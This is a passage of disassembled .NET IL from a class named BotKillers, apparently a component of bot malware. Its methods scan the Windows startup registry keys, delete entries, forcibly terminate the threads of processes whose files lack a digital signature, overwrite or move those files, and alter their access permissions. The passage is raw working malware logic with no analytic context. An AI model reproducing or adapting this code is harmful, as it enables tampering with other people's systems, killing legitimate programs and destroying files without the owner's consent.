      IL_0118:  call       void [mscorlib]System.Threading.Thread::Sleep(int32)
      IL_011d:  nop
      IL_011e:  ldc.i4.s   15
      IL_0120:  stloc.2
      IL_0121:  ldloc.s    efwuhi
      IL_0123:  call       void BotKillers::DestroyFile(string)
      IL_0128:  nop
      IL_0129:  nop
      IL_012a:  nop
      IL_012b:  ldc.i4.s   17
      IL_012d:  stloc.2
      IL_012e:  ldloc.s    V_5
      IL_0130:  callvirt   instance bool [mscorlib]System.Collections.IEnumerator::MoveNext()
      IL_0135:  stloc.s    V_8
      IL_0137:  ldloc.s    V_8
      IL_0139:  brtrue     IL_00ab

      IL_013e:  ldc.i4.s   18
      IL_0140:  stloc.2
      IL_0141:  ldloc.s    V_5
      IL_0143:  brfalse.s  IL_014d

      IL_0145:  ldloc.s    V_5
      IL_0147:  callvirt   instance void [mscorlib]System.IDisposable::Dispose()
      IL_014c:  nop
      IL_014d:  leave      IL_01f3

      IL_0152:  ldloc.1
      IL_0153:  ldc.i4.1
      IL_0154:  add
      IL_0155:  ldc.i4.0
      IL_0156:  stloc.1
      IL_0157:  switch     ( 
                            IL_01ac,
                            IL_0002,
                            IL_000b,
                            IL_0019,
                            IL_0027,
                            IL_0034,
                            IL_0042,
                            IL_0050,
                            IL_0052,
                            IL_006f,
                            IL_00b4,
                            IL_00f2,
                            IL_00fd,
                            IL_0108,
                            IL_0113,
                            IL_011e,
                            IL_0129,
                            IL_012b,
                            IL_013e,
                            IL_014d)
      IL_01ac:  leave.s    IL_01e8

      IL_01ae:  ldloc.2
      IL_01af:  stloc.1
      IL_01b0:  ldloc.0
      IL_01b1:  ldc.i4.s   -2
      IL_01b3:  bgt.s      IL_01b8

      IL_01b5:  ldc.i4.1
      IL_01b6:  br.s       IL_01b9

      IL_01b8:  ldloc.0
      IL_01b9:  switch     ( 
                            IL_01c6,
                            IL_0152)
      IL_01c6:  leave.s    IL_01e8

    }  // end .try
    filter
    {
      IL_01c8:  isinst     [mscorlib]System.Exception
      IL_01cd:  ldnull
      IL_01ce:  cgt.un
      IL_01d0:  ldloc.0
      IL_01d1:  ldc.i4.0
      IL_01d2:  cgt.un
      IL_01d4:  and
      IL_01d5:  ldloc.1
      IL_01d6:  ldc.i4.0
      IL_01d7:  ceq
      IL_01d9:  and
      IL_01da:  endfilter
    }  // end filter
    {  // handler
      IL_01dc:  castclass  [mscorlib]System.Exception
      IL_01e1:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_01e6:  leave.s    IL_01ae

    }  // end handler
    IL_01e8:  ldc.i4     0x800a0033
    IL_01ed:  call       class [mscorlib]System.Exception [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::CreateProjectError(int32)
    IL_01f2:  throw

    IL_01f3:  ldloc.1
    IL_01f4:  brfalse.s  IL_01fc

    IL_01f6:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
    IL_01fb:  nop
    IL_01fc:  ret
  } // end of method BotKillers::RunStartupKiller

  .method public static void  StartupFucker(string regkey,
                                            int32 'type') cil managed
  {
    // Code size       355 (0x163)
    .maxstack  5
    .locals init ([0] class [mscorlib]Microsoft.Win32.RegistryKey reg,
             [1] bool V_1,
             [2] bool V_2,
             [3] string[] V_3,
             [4] int32 V_4,
             [5] string s,
             [6] string asdf,
             [7] bool V_7,
             [8] bool V_8,
             [9] string[] lol,
             [10] bool V_10,
             [11] object[] V_11,
             [12] bool V_12,
             [13] bool V_13,
             [14] bool V_14)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldarg.1
      IL_0003:  ldc.i4.1
      IL_0004:  ceq
      IL_0006:  stloc.1
      IL_0007:  ldloc.1
      IL_0008:  brfalse.s  IL_0017

      IL_000a:  ldsfld     class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.Registry::CurrentUser
      IL_000f:  ldarg.0
      IL_0010:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string)
      IL_0015:  stloc.0
      IL_0016:  nop
      IL_0017:  nop
      IL_0018:  ldarg.1
      IL_0019:  ldc.i4.2
      IL_001a:  ceq
      IL_001c:  stloc.2
      IL_001d:  ldloc.2
      IL_001e:  brfalse.s  IL_002d

      IL_0020:  ldsfld     class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.Registry::LocalMachine
      IL_0025:  ldarg.0
      IL_0026:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string)
      IL_002b:  stloc.0
      IL_002c:  nop
      IL_002d:  nop
      IL_002e:  ldloc.0
      IL_002f:  callvirt   instance string[] [mscorlib]Microsoft.Win32.RegistryKey::GetValueNames()
      IL_0034:  stloc.3
      IL_0035:  ldc.i4.0
      IL_0036:  stloc.s    V_4
      IL_0038:  br         IL_0142

      IL_003d:  ldloc.3
      IL_003e:  ldloc.s    V_4
      IL_0040:  ldelem.ref
      IL_0041:  stloc.s    s
      .try
      {
        IL_0043:  nop
        IL_0044:  ldloc.0
        IL_0045:  ldloc.s    s
        IL_0047:  callvirt   instance object [mscorlib]Microsoft.Win32.RegistryKey::GetValue(string)
        IL_004c:  callvirt   instance string [mscorlib]System.Object::ToString()
        IL_0051:  stloc.s    asdf
        IL_0053:  ldloc.s    asdf
        IL_0055:  ldstr      "-"
        IL_005a:  callvirt   instance bool [mscorlib]System.String::Contains(string)
        IL_005f:  stloc.s    V_7
        IL_0061:  ldloc.s    V_7
        IL_0063:  brfalse.s  IL_00b2

        IL_0065:  ldloc.s    asdf
        IL_0067:  ldstr      "\""
        IL_006c:  callvirt   instance bool [mscorlib]System.String::Contains(string)
        IL_0071:  stloc.s    V_8
        IL_0073:  ldloc.s    V_8
        IL_0075:  brfalse.s  IL_0089

        IL_0077:  ldloc.s    asdf
        IL_0079:  ldstr      "\""
        IL_007e:  ldsfld     string [mscorlib]System.String::Empty
        IL_0083:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                              string)
        IL_0088:  pop
        IL_0089:  nop
        .try
        {
          IL_008a:  nop
          IL_008b:  ldloc.s    asdf
          IL_008d:  ldstr      " -"
          IL_0092:  ldc.i4.m1
          IL_0093:  ldc.i4.0
          IL_0094:  call       string[] [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::Split(string,
                                                                                                    string,
                                                                                                    int32,
                                                                                                    valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.CompareMethod)
          IL_0099:  stloc.s    lol
          IL_009b:  ldloc.s    lol
          IL_009d:  ldc.i4.0
          IL_009e:  ldelem.ref
          IL_009f:  stloc.s    asdf
          IL_00a1:  leave.s    IL_00b0

        }  // end .try
        catch [mscorlib]System.Exception 
        {
          IL_00a3:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
          IL_00a8:  nop
          IL_00a9:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
          IL_00ae:  leave.s    IL_00b0

        }  // end handler
        IL_00b0:  nop
        IL_00b1:  nop
        IL_00b2:  nop
        IL_00b3:  ldloc.s    asdf
        IL_00b5:  ldstr      "\""
        IL_00ba:  callvirt   instance bool [mscorlib]System.String::Contains(string)
        IL_00bf:  stloc.s    V_10
        IL_00c1:  ldloc.s    V_10
        IL_00c3:  brfalse.s  IL_00e5

        IL_00c5:  ldloc.s    asdf
        IL_00c7:  ldc.i4.1
        IL_00c8:  newarr     [mscorlib]System.Char
        IL_00cd:  dup
        IL_00ce:  ldc.i4.0
        IL_00cf:  ldc.i4.s   34
        IL_00d1:  stelem.i2
        IL_00d2:  callvirt   instance string[] [mscorlib]System.String::Split(char[])
        IL_00d7:  stloc.s    V_11
        IL_00d9:  ldloc.s    V_11
        IL_00db:  ldc.i4.1
        IL_00dc:  ldelem.ref
        IL_00dd:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(object)
        IL_00e2:  stloc.s    asdf
        IL_00e4:  nop
        IL_00e5:  nop
        IL_00e6:  ldloc.s    asdf
        IL_00e8:  call       string [System.Windows.Forms]System.Windows.Forms.Application::get_ExecutablePath()
        IL_00ed:  callvirt   instance bool [mscorlib]System.String::Contains(string)
        IL_00f2:  ldc.i4.0
        IL_00f3:  ceq
        IL_00f5:  stloc.s    V_12
        IL_00f7:  ldloc.s    V_12
        IL_00f9:  brfalse.s  IL_012a

        IL_00fb:  ldarg.1
        IL_00fc:  ldloc.s    s
        IL_00fe:  ldarg.0
        IL_00ff:  ldloc.s    asdf
        IL_0101:  call       void BotKillers::RemoveKey(int32,
                                                        string,
                                                        string,
                                                        string)
        IL_0106:  nop
        IL_0107:  ldloc.s    asdf
        IL_0109:  call       bool BotKillers/WinTrust::VerifyEmbeddedSignature(string)
        IL_010e:  ldc.i4.0
        IL_010f:  ceq
        IL_0111:  stloc.s    V_13
        IL_0113:  ldloc.s    V_13
        IL_0115:  brfalse.s  IL_0128

        IL_0117:  ldloc.s    asdf
        IL_0119:  call       void BotKillers::TerminateProcessPath(string)
        IL_011e:  nop
        IL_011f:  ldloc.s    asdf
        IL_0121:  call       void BotKillers::DestroyFile(string)
        IL_0126:  nop
        IL_0127:  nop
        IL_0128:  nop
        IL_0129:  nop
        IL_012a:  nop
        IL_012b:  leave.s    IL_013a

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_012d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0132:  nop
        IL_0133:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_0138:  leave.s    IL_013a

      }  // end handler
      IL_013a:  nop
      IL_013b:  nop
      IL_013c:  ldloc.s    V_4
      IL_013e:  ldc.i4.1
      IL_013f:  add.ovf
      IL_0140:  stloc.s    V_4
      IL_0142:  ldloc.s    V_4
      IL_0144:  ldloc.3
      IL_0145:  ldlen
      IL_0146:  conv.i4
      IL_0147:  clt
      IL_0149:  stloc.s    V_14
      IL_014b:  ldloc.s    V_14
      IL_014d:  brtrue     IL_003d

      IL_0152:  leave.s    IL_0161

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0154:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0159:  nop
      IL_015a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_015f:  leave.s    IL_0161

    }  // end handler
    IL_0161:  nop
    IL_0162:  ret
  } // end of method BotKillers::StartupFucker

  .method public static void  RemoveKey(int32 Reg,
                                        string file,
                                        string reglocation,
                                        string FileLocation) cil managed
  {
    // Code size       99 (0x63)
    .maxstack  3
    .locals init ([0] string name,
             [1] class [mscorlib]Microsoft.Win32.RegistryKey key,
             [2] bool V_2,
             [3] class [mscorlib]Microsoft.Win32.RegistryKey V_3,
             [4] bool V_4)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldarg.2
      IL_0003:  stloc.0
      IL_0004:  ldnull
      IL_0005:  stloc.1
      IL_0006:  ldarg.0
      IL_0007:  ldc.i4.1
      IL_0008:  ceq
      IL_000a:  stloc.2
      IL_000b:  ldloc.2
      IL_000c:  brfalse.s  IL_001e

      IL_000e:  ldsfld     class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.Registry::CurrentUser
      IL_0013:  ldloc.0
      IL_0014:  ldc.i4.1
      IL_0015:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_001a:  stloc.1
      IL_001b:  nop
      IL_001c:  br.s       IL_002d

      IL_001e:  nop
      IL_001f:  ldsfld     class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.Registry::LocalMachine
      IL_0024:  ldloc.0
      IL_0025:  ldc.i4.1
      IL_0026:  callvirt   instance class [mscorlib]Microsoft.Win32.RegistryKey [mscorlib]Microsoft.Win32.RegistryKey::OpenSubKey(string,
                                                                                                                                  bool)
      IL_002b:  stloc.1
      IL_002c:  nop
      IL_002d:  nop
      IL_002e:  ldloc.1
      IL_002f:  stloc.3
      .try
      {
        IL_0030:  ldloc.1
        IL_0031:  ldnull
        IL_0032:  cgt.un
        IL_0034:  stloc.s    V_4
        IL_0036:  ldloc.s    V_4
        IL_0038:  brfalse.s  IL_0043

        IL_003a:  ldloc.1
        IL_003b:  ldarg.1
        IL_003c:  callvirt   instance void [mscorlib]Microsoft.Win32.RegistryKey::DeleteValue(string)
        IL_0041:  nop
        IL_0042:  nop
        IL_0043:  nop
        IL_0044:  leave.s    IL_0052

      }  // end .try
      finally
      {
        IL_0046:  nop
        IL_0047:  ldloc.3
        IL_0048:  brfalse.s  IL_0051

        IL_004a:  ldloc.3
        IL_004b:  callvirt   instance void [mscorlib]System.IDisposable::Dispose()
        IL_0050:  nop
        IL_0051:  endfinally
      }  // end handler
      IL_0052:  leave.s    IL_0061

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0054:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0059:  nop
      IL_005a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_005f:  leave.s    IL_0061

    }  // end handler
    IL_0061:  nop
    IL_0062:  ret
  } // end of method BotKillers::RemoveKey

  .method public static void  DestroyFile(string path) cil managed noinlining nooptimization
  {
    // Code size       177 (0xb1)
    .maxstack  6
    .locals init ([0] bool V_0,
             [1] class [mscorlib]System.Random r,
             [2] class [mscorlib]System.IO.DirectoryInfo FolderInfo,
             [3] class [mscorlib]System.Security.AccessControl.DirectorySecurity FolderAcl)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldarg.0
      IL_0003:  call       bool [mscorlib]System.IO.File::Exists(string)
      IL_0008:  stloc.0
      IL_0009:  ldloc.0
      IL_000a:  brfalse    IL_009f

      IL_000f:  newobj     instance void [mscorlib]System.Random::.ctor()
      IL_0014:  stloc.1
      .try
      {
        IL_0015:  nop
        IL_0016:  ldarg.0
        IL_0017:  call       void BotKillers::AllowAccess(string)
        IL_001c:  nop
        IL_001d:  call       class My.MyComputer My.MyProject::get_Computer()
        IL_0022:  callvirt   instance class [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy [Microsoft.VisualBasic]Microsoft.VisualBasic.Devices.ServerComputer::get_FileSystem()
        IL_0027:  ldarg.0
        IL_0028:  call       string [mscorlib]System.IO.Path::GetTempPath()
        IL_002d:  ldloc.1
        IL_002e:  ldc.i4     0x2710
        IL_0033:  ldc.i4     0x15f90
        IL_0038:  callvirt   instance int32 [mscorlib]System.Random::Next(int32,
                                                                          int32)
        IL_003d:  call       string [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Conversions::ToString(int32)
        IL_0042:  call       string [mscorlib]System.String::Concat(string,
                                                                    string)
        IL_0047:  callvirt   instance void [Microsoft.VisualBasic]Microsoft.VisualBasic.MyServices.FileSystemProxy::MoveFile(string,
                                                                                                                             string)
        IL_004c:  nop
        IL_004d:  ldarg.0
        IL_004e:  ldsfld     string [mscorlib]System.String::Empty
        IL_0053:  call       void [mscorlib]System.IO.File::WriteAllText(string,
                                                                         string)
        IL_0058:  nop
        IL_0059:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.FileSystem::FreeFile()
        IL_005e:  ldarg.0
        IL_005f:  ldc.i4.1
        IL_0060:  ldc.i4.m1
        IL_0061:  ldc.i4.0
        IL_0062:  ldc.i4.m1
        IL_0063:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.FileSystem::FileOpen(int32,
                                                                                                    string,
                                                                                                    valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.OpenMode,
                                                                                                    valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.OpenAccess,
                                                                                                    valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.OpenShare,
                                                                                                    int32)
        IL_0068:  nop
        IL_0069:  ldarg.0
        IL_006a:  call       void BotKillers::KillFile(string)
        IL_006f:  nop
        IL_0070:  leave.s    IL_009d

      }  // end .try
      catch [mscorlib]System.Exception 
      {
        IL_0072:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
        IL_0077:  nop
        IL_0078:  ldarg.0
        IL_0079:  newobj     instance void [mscorlib]System.IO.DirectoryInfo::.ctor(string)
        IL_007e:  stloc.2
        IL_007f:  newobj     instance void [mscorlib]System.Security.AccessControl.DirectorySecurity::.ctor()
        IL_0084:  stloc.3
        IL_0085:  ldloc.3
        IL_0086:  ldc.i4.1
        IL_0087:  ldc.i4.0
        IL_0088:  callvirt   instance void [mscorlib]System.Security.AccessControl.ObjectSecurity::SetAccessRuleProtection(bool,
                                                                                                                           bool)
        IL_008d:  nop
        IL_008e:  ldloc.2
        IL_008f:  ldloc.3
        IL_0090:  callvirt   instance void [mscorlib]System.IO.DirectoryInfo::SetAccessControl(class [mscorlib]System.Security.AccessControl.DirectorySecurity)
        IL_0095:  nop
        IL_0096:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
        IL_009b:  leave.s    IL_009d

      }  // end handler
      IL_009d:  nop
      IL_009e:  nop
      IL_009f:  nop
      IL_00a0:  leave.s    IL_00af

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00a2:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00a7:  nop
      IL_00a8:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00ad:  leave.s    IL_00af

    }  // end handler
    IL_00af:  nop
    IL_00b0:  ret
  } // end of method BotKillers::DestroyFile

  .method public static bool  IsAdmin() cil managed
  {
    // Code size       46 (0x2e)
    .maxstack  2
    .locals init ([0] bool IsAdmin,
             [1] class [mscorlib]System.Security.Principal.WindowsIdentity id,
             [2] class [mscorlib]System.Security.Principal.WindowsPrincipal p)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  call       class [mscorlib]System.Security.Principal.WindowsIdentity [mscorlib]System.Security.Principal.WindowsIdentity::GetCurrent()
      IL_0007:  stloc.1
      IL_0008:  ldloc.1
      IL_0009:  newobj     instance void [mscorlib]System.Security.Principal.WindowsPrincipal::.ctor(class [mscorlib]System.Security.Principal.WindowsIdentity)
      IL_000e:  stloc.2
      IL_000f:  ldloc.2
      IL_0010:  ldc.i4     0x220
      IL_0015:  callvirt   instance bool [mscorlib]System.Security.Principal.WindowsPrincipal::IsInRole(valuetype [mscorlib]System.Security.Principal.WindowsBuiltInRole)
      IL_001a:  stloc.0
      IL_001b:  leave.s    IL_002c

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_001d:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0022:  nop
      IL_0023:  ldc.i4.0
      IL_0024:  stloc.0
      IL_0025:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_002a:  leave.s    IL_002c

    }  // end handler
    IL_002c:  ldloc.0
    IL_002d:  ret
  } // end of method BotKillers::IsAdmin

  .method public static void  AllowAccess(string location) cil managed
  {
    // Code size       51 (0x33)
    .maxstack  3
    .locals init ([0] string FolderPath,
             [1] class [mscorlib]System.IO.DirectoryInfo FolderInfo,
             [2] class [mscorlib]System.Security.AccessControl.DirectorySecurity FolderAcl)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldarg.0
      IL_0003:  stloc.0
      IL_0004:  ldloc.0
      IL_0005:  newobj     instance void [mscorlib]System.IO.DirectoryInfo::.ctor(string)
      IL_000a:  stloc.1
      IL_000b:  newobj     instance void [mscorlib]System.Security.AccessControl.DirectorySecurity::.ctor()
      IL_0010:  stloc.2
      IL_0011:  ldloc.2
      IL_0012:  ldc.i4.0
      IL_0013:  ldc.i4.1
      IL_0014:  callvirt   instance void [mscorlib]System.Security.AccessControl.ObjectSecurity::SetAccessRuleProtection(bool,
                                                                                                                         bool)
      IL_0019:  nop
      IL_001a:  ldloc.1
      IL_001b:  ldloc.2
      IL_001c:  callvirt   instance void [mscorlib]System.IO.DirectoryInfo::SetAccessControl(class [mscorlib]System.Security.AccessControl.DirectorySecurity)
      IL_0021:  nop
      IL_0022:  leave.s    IL_0031

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_0024:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_0029:  nop
      IL_002a:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_002f:  leave.s    IL_0031

    }  // end handler
    IL_0031:  nop
    IL_0032:  ret
  } // end of method BotKillers::AllowAccess

  .method public static void  TerminateProcessPath(string Path) cil managed
  {
    // Code size       246 (0xf6)
    .maxstack  4
    .locals init ([0] bool V_0,
             [1] class [System]System.Diagnostics.Process[] Proc,
             [2] bool V_2,
             [3] string[] lol,
             [4] string[] V_4,
             [5] int32 V_5,
             [6] string xd,
             [7] bool V_7,
             [8] bool V_8,
             [9] bool V_9,
             [10] int32 V_10,
             [11] int32 x,
             [12] class [System]System.Diagnostics.Process p,
             [13] bool V_13)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldarg.0
      IL_0003:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::GetCurrentProcess()
      IL_0008:  callvirt   instance string [System]System.Diagnostics.Process::get_ProcessName()
      IL_000d:  callvirt   instance string [mscorlib]System.String::ToString()
      IL_0012:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0017:  ldc.i4.0
      IL_0018:  ceq
      IL_001a:  stloc.0
      IL_001b:  ldloc.0
      IL_001c:  brfalse    IL_00e4

      IL_0021:  ldarg.0
      IL_0022:  ldstr      "\\"
      IL_0027:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_002c:  stloc.2
      IL_002d:  ldloc.2
      IL_002e:  brfalse.s  IL_0079

      IL_0030:  ldarg.0
      IL_0031:  ldstr      "\\"
      IL_0036:  ldc.i4.m1
      IL_0037:  ldc.i4.0
      IL_0038:  call       string[] [Microsoft.VisualBasic]Microsoft.VisualBasic.Strings::Split(string,
                                                                                                string,
                                                                                                int32,
                                                                                                valuetype [Microsoft.VisualBasic]Microsoft.VisualBasic.CompareMethod)
      IL_003d:  stloc.3
      IL_003e:  ldloc.3
      IL_003f:  stloc.s    V_4
      IL_0041:  ldc.i4.0
      IL_0042:  stloc.s    V_5
      IL_0044:  br.s       IL_006a

      IL_0046:  ldloc.s    V_4
      IL_0048:  ldloc.s    V_5
      IL_004a:  ldelem.ref
      IL_004b:  stloc.s    xd
      IL_004d:  ldloc.s    xd
      IL_004f:  ldstr      ".exe"
      IL_0054:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0059:  stloc.s    V_7
      IL_005b:  ldloc.s    V_7
      IL_005d:  brfalse.s  IL_0063

      IL_005f:  ldloc.s    xd
      IL_0061:  starg.s    Path
      IL_0063:  nop
      IL_0064:  ldloc.s    V_5
      IL_0066:  ldc.i4.1
      IL_0067:  add.ovf
      IL_0068:  stloc.s    V_5
      IL_006a:  ldloc.s    V_5
      IL_006c:  ldloc.s    V_4
      IL_006e:  ldlen
      IL_006f:  conv.i4
      IL_0070:  clt
      IL_0072:  stloc.s    V_8
      IL_0074:  ldloc.s    V_8
      IL_0076:  brtrue.s   IL_0046

      IL_0078:  nop
      IL_0079:  nop
      IL_007a:  ldarg.0
      IL_007b:  ldstr      ".exe"
      IL_0080:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_0085:  stloc.s    V_9
      IL_0087:  ldloc.s    V_9
      IL_0089:  brfalse.s  IL_009d

      IL_008b:  ldarg.0
      IL_008c:  ldstr      ".exe"
      IL_0091:  ldsfld     string [mscorlib]System.String::Empty
      IL_0096:  callvirt   instance string [mscorlib]System.String::Replace(string,
                                                                            string)
      IL_009b:  starg.s    Path
      IL_009d:  call       class [System]System.Diagnostics.Process[] [System]System.Diagnostics.Process::GetProcesses()
      IL_00a2:  stloc.1
      IL_00a3:  ldloc.1
      IL_00a4:  ldlen
      IL_00a5:  conv.i4
      IL_00a6:  ldc.i4.1
      IL_00a7:  sub.ovf
      IL_00a8:  stloc.s    V_10
      IL_00aa:  ldc.i4.0
      IL_00ab:  stloc.s    x
      IL_00ad:  br.s       IL_00dd

      IL_00af:  ldloc.1
      IL_00b0:  ldloc.s    x
      IL_00b2:  ldelem.ref
      IL_00b3:  stloc.s    p
      IL_00b5:  ldloc.s    p
      IL_00b7:  callvirt   instance string [System]System.Diagnostics.Process::get_ProcessName()
      IL_00bc:  ldarg.0
      IL_00bd:  callvirt   instance bool [mscorlib]System.String::Contains(string)
      IL_00c2:  stloc.s    V_13
      IL_00c4:  ldloc.s    V_13
      IL_00c6:  brfalse.s  IL_00d6

      IL_00c8:  ldloc.s    p
      IL_00ca:  callvirt   instance int32 [System]System.Diagnostics.Process::get_Id()
      IL_00cf:  call       void BotKillers::TerminateProcess(int32)
      IL_00d4:  nop
      IL_00d5:  nop
      IL_00d6:  nop
      IL_00d7:  ldloc.s    x
      IL_00d9:  ldc.i4.1
      IL_00da:  add.ovf
      IL_00db:  stloc.s    x
      IL_00dd:  ldloc.s    x
      IL_00df:  ldloc.s    V_10
      IL_00e1:  ble.s      IL_00af

      IL_00e3:  nop
      IL_00e4:  nop
      IL_00e5:  leave.s    IL_00f4

    }  // end .try
    catch [mscorlib]System.Exception 
    {
      IL_00e7:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::SetProjectError(class [mscorlib]System.Exception)
      IL_00ec:  nop
      IL_00ed:  call       void [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.ProjectData::ClearProjectError()
      IL_00f2:  leave.s    IL_00f4

    }  // end handler
    IL_00f4:  nop
    IL_00f5:  ret
  } // end of method BotKillers::TerminateProcessPath

  .method public static void  TerminateProcess(int32 PID) cil managed
  {
    // Code size       190 (0xbe)
    .maxstack  3
    .locals init ([0] class [System]System.Diagnostics.Process processById,
             [1] bool V_1,
             [2] class [mscorlib]System.Collections.IEnumerator enumerator,
             [3] class [System]System.Diagnostics.ProcessThread current,
             [4] native int hThread,
             [5] bool V_5,
             [6] bool V_6,
             [7] bool V_7)
    IL_0000:  nop
    .try
    {
      IL_0001:  nop
      IL_0002:  ldarg.0
      IL_0003:  call       class [System]System.Diagnostics.Process [System]System.Diagnostics.Process::GetProcessById(int32)
      IL_0008:  stloc.0
      IL_0009:  ldloc.0
      IL_000a:  callvirt   instance string [System]System.Diagnostics.Process::get_ProcessName()
      IL_000f:  ldsfld     string [mscorlib]System.String::Empty
      IL_0014:  ldc.i4.0
      IL_0015:  call       int32 [Microsoft.VisualBasic]Microsoft.VisualBasic.CompilerServices.Operators::CompareString(string,
                                                                                                                        string,
                                                                                                                        bool)
      IL_001a:  ldc.i4.0
      IL_001b:  cgt.un
      IL_001d:  stloc.1
      IL_001e:  ldloc.1
      IL_001f:  brfalse    IL_00ac

      .try
      {
        IL_0024:  nop
        IL_0025:  ldloc.0
        IL_0026:  callvirt   instance class [System]System.Diagnostics.ProcessThreadCollection [System]System.Diagnostics.Process::get_Threads()
        IL_002b:  callvirt   instance class [mscorlib]System.Collections.IEnumerator [mscorlib]System.Collections.ReadOnlyCollectionBase::GetEnumerator()
        IL_0030:  stloc.2
        IL_0031:  br.s       IL_007d

        IL_0033:  ldloc.2
        IL_0034:  callvirt   instance object [mscorlib]System.Collections.IEnumerator::get_Current()
        IL_0039:  castclass  [System]System.Diagnostics.ProcessThread
        IL_003e:  stloc.3
        IL_003f:  ldc.i4.3
        IL_0040:  ldc.i4.1
        IL_0041:  ldloc.3
        IL_0042:  callvirt   instance int32 [System]System.Diagnostics.ProcessThread::get_Id()
        IL_0047:  conv.ovf.u4
        IL_0048:  call       native int BotKillers::OpenThread(valuetype BotKillers/ThreadAccess,
                                                               bool,
                                                               uint32)
        IL_004d:  stloc.s    hThread
        IL_004f:  ldloc.s    hThread
        IL_0051:  ldsfld     native int [mscorlib]System.IntPtr::Zero
        IL_0056:  call       bool [mscorlib]System.IntPtr::op_Inequality(native int,
                                                                         native int)
        IL_005b:  stloc.s    V_5
        IL_005d:  ldloc.s    V_5
        IL_005f:  brfalse.s  IL_007b

        IL_0061:  ldloc.s    hThread
        IL_0063:  call       int32 BotKillers::SuspendThread(native int)
        IL_0068:  pop
        IL_0069:  ldloc.s    hThread
        IL_006b:  ldc.i4.1
        IL_006c:  call       bool BotKillers::TerminateThread(native int,
                                                              uint32)
        IL_0071:  pop
        IL_0072:  ldloc.s    hThread
        IL_0074:  call       bool BotKillers::CloseHandle(native int)
        IL_0079:  pop
        IL_007a:  nop
        IL_007b:  nop
        IL_007c:  nop
        IL_007d:  ldloc.2
